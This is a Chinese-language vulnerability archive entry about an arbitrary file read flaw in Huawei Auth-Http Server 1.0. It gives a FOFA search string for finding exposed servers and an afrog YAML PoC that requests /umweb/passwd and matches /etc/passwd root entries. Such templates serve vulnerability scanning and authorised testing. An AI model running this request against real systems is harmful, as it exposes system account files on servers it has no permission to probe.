---
title: 'huawei-auth-http-fileread: 华为Auth-HTTP服务器任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: 华为Auth-HTTP服务器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huawei-auth-http-fileread.yaml
biupoc_url: https://poc.biu.life/ti/rsrmdjRDuRQzTTiExkWp4e3Hr_1s1369fulThTi5e5y7LPhKpqZjPz-SeX_d76hf5Ziw4y-EnRRwUWg1LjoIirJZYCqNjN1Mi0pVVpm16MFfXLvfOJk6DaN6bWEtRPvS1Lk7dA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8D%8E%E4%B8%BAAuth-Http%20Serve/%E5%8D%8E%E4%B8%BAAuth-Http%20Serve%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://juejin.cn/post/7317854227748388864
- https://blog.csdn.net/jjjj1029056414/article/details/134934001
- https://cn-sec.com/archives/2246823.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/huawei/huawei-auth-http-server-fileread.yaml
- https://cn-sec.com/archives/2238798.html
- https://buaq.net/go-200496.html
- https://zone.ci/vulns/msec/307852.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-authhttp-lfi.yaml
- https://github.com/jjjj1029056414/selfpoc/blob/main/huawei-Auth-Http-fileread.py
---

# huawei-auth-http-fileread: 华为Auth-HTTP服务器任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rsrmdjRDuRQzTTiExkWp4e3Hr_1s1369fulThTi5e5y7LPhKpqZjPz-SeX_d76hf5Ziw4y-EnRRwUWg1LjoIirJZYCqNjN1Mi0pVVpm16MFfXLvfOJk6DaN6bWEtRPvS1Lk7dA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华为Auth-HTTP服务器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

华为Auth-Http Server 1.0存在任意文件读取，攻击者可通过该漏洞读取任意文件。fofa: server="Huawei Auth-Http Server 1.0"

## PoC

```yaml
id: huawei-auth-http-fileread

info:
  name: 华为Auth-HTTP服务器任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    华为Auth-Http Server 1.0存在任意文件读取，攻击者可通过该漏洞读取任意文件。
    fofa: server="Huawei Auth-Http Server 1.0"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzIxMTg1ODAwNw==&mid=2247498499&idx=1&sn=6850c3e9a3df795e48ba9a10c9772ddd
  tags: huawei,auth-http
  created: 2023/11/28

rules:
  r0:
    request:
      method: GET
      path: /umweb/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_huawei-auth-http-fileread-华为auth-http服务器任意文件读取漏洞.yaml`](../../pocs/2025/2025_huawei-auth-http-fileread-华为auth-http服务器任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huawei-auth-http-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8D%8E%E4%B8%BAAuth-Http%20Serve/%E5%8D%8E%E4%B8%BAAuth-Http%20Serve%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://juejin.cn/post/7317854227748388864
- https://blog.csdn.net/jjjj1029056414/article/details/134934001
- https://cn-sec.com/archives/2246823.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/huawei/huawei-auth-http-server-fileread.yaml
- https://cn-sec.com/archives/2238798.html
- https://buaq.net/go-200496.html
- https://zone.ci/vulns/msec/307852.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-authhttp-lfi.yaml
- https://github.com/jjjj1029056414/selfpoc/blob/main/huawei-Auth-Http-fileread.py
